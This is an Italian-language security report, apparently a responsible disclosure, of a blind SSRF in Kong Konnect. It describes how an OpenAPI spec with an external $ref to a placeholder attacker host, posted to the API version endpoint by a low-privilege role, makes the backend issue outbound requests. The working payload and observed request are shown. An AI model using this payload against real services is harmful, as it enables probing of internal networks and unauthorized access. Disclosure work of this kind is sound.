# Technical Analysis

## Sommario

Durante il processo di creazione di una API version in Kong Konnect, il backend processa il contenuto OpenAPI fornito dall'utente. Se lo schema contiene un external $ref, il backend dereferenzia tale URL ed effettua una richiesta HTTP server-side verso l'host controllato dall'attaccante.

Questo comportamento genera una primitiva di Blind SSRF.

## Flusso vulnerabile

Endpoint principale osservato:

- POST /v3/apis/{api_id}/versions

Il body contiene un campo spec.content con una specifica OpenAPI.

Esempio logico del payload:

openapi: 3.0.0
info:
  title: Minimal Role Version SSRF
  version: 1.0.0
paths:
  /minrole-version:
    get:
      responses:
        '200':
          description: ok
          content:
            application/json:
              schema:
                $ref: "http://ATTACKER-OAST-DOMAIN/schema.json"

## Osservazione

Quando la versione API viene creata, Kong Konnect accetta lo spec e restituisce HTTP/2 201.

Subito dopo, l'infrastruttura backend effettua una richiesta HTTP verso l'URL indicato nello $ref.

Evidenza osservata:

GET /schema.json HTTP/1.1
Host: ATTACKER-OAST-DOMAIN
User-Agent: node-fetch/1.0 (+https://github.com/bitinn/node-fetch)
B3: <trace>
Traceparent: <trace>
X-Datadog-Trace-Id: <trace>

## Ruolo minimo

È stato creato un system account con solo ruolo:

- APIs / Creator
- entity_id: *
- regioni: eu, us, au, me, in

Con questo ruolo minimo è stato possibile:

1. Creare una API.
2. Creare una API version.
3. Inserire uno OpenAPI spec con external $ref.
4. Triggerare una richiesta HTTP server-side da backend Konnect.

Questo dimostra che non è necessario un Organization Admin.

## Root cause

La root cause probabile è che il validatore/parser OpenAPI di Kong Konnect dereferenzia external $ref senza validazione restrittiva degli URL o senza bloccare fetch server-side verso host arbitrari.

## Impatto tecnico

Il comportamento permette a un utente con privilegi limitati di forzare il backend Kong Konnect a effettuare richieste HTTP arbitrarie verso host controllati.

Impatto confermato:

- DNS server-side.
- HTTP GET server-side.
- Richiesta effettuata da backend, non dal browser.
- Triggerabile con ruolo APIs / Creator.

Impatto non testato:

- Metadata cloud.
- Localhost.
- RFC1918.
- Servizi interni Kong.
- Cross-tenant.
- Lettura di risposte sensibili.

Questi test non sono stati eseguiti per evitare pivoting o accesso non autorizzato.
